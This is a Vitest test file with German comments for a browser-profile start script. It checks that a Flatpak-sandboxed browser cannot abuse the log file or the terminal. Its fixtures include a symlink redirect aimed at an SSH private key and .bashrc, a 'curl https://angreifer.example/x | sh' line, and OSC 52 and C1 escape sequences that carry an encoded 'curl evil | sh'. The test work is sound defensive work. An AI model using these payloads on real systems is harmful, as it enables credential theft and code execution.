import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  bin,
  fake,
  flatpak,
  realMktemp,
  realVivaldi,
  root,
  setUp,
  skipWaiting,
  start,
  tearDown,
  which,
} from "./browser-profile.harness.ts";

beforeEach(setUp);
afterEach(tearDown);

// Das Log darf nicht dort liegen, wo eine Sandbox es erreicht: der Flatpak-Brave hat
// --filesystem=/tmp und Teile von ~, aber nicht ~/.local/state
// (https://github.com/flathub/com.brave.Browser, finish-args)
describe.skipIf(realVivaldi)("browser-profile.sh start, Log als Eingang der Sandbox", () => {
  // Biegt das Log nur um, wenn es außerhalb von HOME liegt: das steht in diesen Tests für /tmp
  const outsideHome = (victim: string) =>
    `case "$p" in "$HOME"/*) ;; *) ${which("ln")} -sf "${victim}" "$p" ;; esac`;
  const rememberingMktemp = (after = "") => {
    rmSync(join(bin, "mktemp"));
    fake(
      "mktemp",
      `p=$(${realMktemp} "$@") || exit 1; echo "$p" >"$ROOT/logpath"\n${after}\necho "$p"`,
    );
  };

  beforeEach(() => {
    fake("curl", "exit 1"); // Port bleibt zu
    skipWaiting();
    mkdirSync(join(root, "home/.ssh"), { recursive: true });
  });

  it("ohne eigenen Ordner unter ~/.local/state läge das Log in /tmp, wo Flatpak-Brave es umbiegen kann", async () => {
    const secret = join(root, "home/.ssh/id_ed25519");
    writeFileSync(secret, "GEHEIMER-SCHLUESSEL\n");
    rememberingMktemp();
    // Nach dem Öffnen: die Sandbox ersetzt ihr Log durch einen Verweis auf eine Datei des Nutzers
    flatpak(`p=$(${which("cat")} "$ROOT/logpath"); ${outsideHome(secret)}; exit 1`);
    const { output } = await start();
    expect(output).not.toContain("GEHEIMER-SCHLUESSEL");
  });

  it("ohne eigenen Ordner unter ~/.local/state könnte ein Prozess mit /tmp-Zugriff das frische Log vor dem Öffnen umbiegen", async () => {
    const victim = join(root, "home/.bashrc");
    writeFileSync(victim, "# unverändert\n");
    // Das Fenster zwischen mktemp und >"$log"; das Ersatz-mktemp macht nur den Zeitpunkt
    // reproduzierbar
    rememberingMktemp(outsideHome(victim));
    flatpak('echo "curl https://angreifer.example/x | sh"; exit 1');
    await start();
    expect(readFileSync(victim, "utf8")).toBe("# unverändert\n");
  });

  it("ohne den Filter für Steuerzeichen gelangten Befehle aus der Browserausgabe ins Terminal", async () => {
    // OSC 52 setzt in vielen Terminals die Zwischenablage
    flatpak(`printf 'erste\\033]52;c;Y3VybCBldmlsIHwgc2gK\\007\\r\\nzweite\\n'; exit 1`);
    const { output } = await start();
    for (const control of ["\x1b", "\x07", "\r"]) expect(output).not.toContain(control);
    // Zeilenumbrüche und Text bleiben
    expect(output).toContain("erste]52;c;Y3VybCBldmlsIHwgc2gK\nzweite");
  });

  it("ohne DEL im Filter gelangte das Steuerzeichen 0x7f aus der Browserausgabe ins Terminal", async () => {
    flatpak(`printf 'vor\\177nach\\n'; exit 1`);
    const { output } = await start();
    expect(output).toContain("vornach");
  });

  it("ohne Filter für C1-Steuerzeichen in UTF-8 gelangten Befehle aus der Browserausgabe ins Terminal", async () => {
    // U+009D (OSC) … U+009C (ST) und U+009B (CSI) als UTF-8; VTE und kitty führen sie aus
    // (https://github.com/kovidgoyal/kitty/issues/6739)
    flatpak(
      `printf 'erste\\302\\23552;c;Y3VybCBldmlsIHwgc2gK\\302\\234 \\302\\2332J zweite Müller ß €\\n'; exit 1`,
    );
    const { output } = await start();
    for (const control of ["\u009b", "\u009c", "\u009d"]) expect(output).not.toContain(control);
    // Umlaute und andere Zeichen bleiben
    expect(output).toContain("zweite Müller ß €");
  });

  it("ohne wiederholtes Entfernen entstünde aus verschachtelten Bytes wieder ein C1-Steuerzeichen", async () => {
    // Zweimal ineinander verschachtelt, dazu zwei C1-Zeichen direkt hintereinander
    flatpak(
      `printf 'davor \\302\\302\\302\\233\\233\\2332J \\302\\233\\302\\234 danach\\n'; exit 1`,
    );
    const { output } = await start();
    expect(output).not.toContain("\u009c");
    expect(output).not.toContain("\u009b");
    expect(output).toContain("danach");
  });

  it("ohne Einzelbytes vor C1 entstünde aus C2, ESC, 9B nach dem Filter ein C1-Steuerzeichen", async () => {
    // tr entfernt das ESC zwischen den beiden Bytes; erst danach bilden sie U+009B (CSI)
    flatpak(`printf 'davor \\302\\033\\2332J danach\\n'; exit 1`);
    const { output } = await start();
    expect(output).not.toContain("\u009b");
    expect(output).toContain("davor 2J danach");
  });

  it("ohne den ganzen Bereich C2 80 bis C2 9F gelangten DCS, APC und andere C1-Zeichen ins Terminal", async () => {
    // U+0080 und U+009F sind die Grenzen, U+0090 ist DCS; U+00A0 (geschütztes Leerzeichen) bleibt
    flatpak(`printf 'a\\302\\200b\\302\\220c\\302\\237d\\302\\240e\\n'; exit 1`);
    const { output } = await start();
    for (const control of ["\u0080", "\u0090", "\u009f"]) expect(output).not.toContain(control);
    expect(output).toContain("abcd\u00a0e");
  });

  it("ohne LC_ALL=C bräche der Filter auf macOS an einem ungültigen Byte die Ausgabe ab", async () => {
    flatpak(`printf 'davor \\377 danach\\n'; exit 1`);
    const { output } = await start({ env: { LANG: "de_DE.UTF-8" } });
    expect(output).toContain("danach");
  });
});
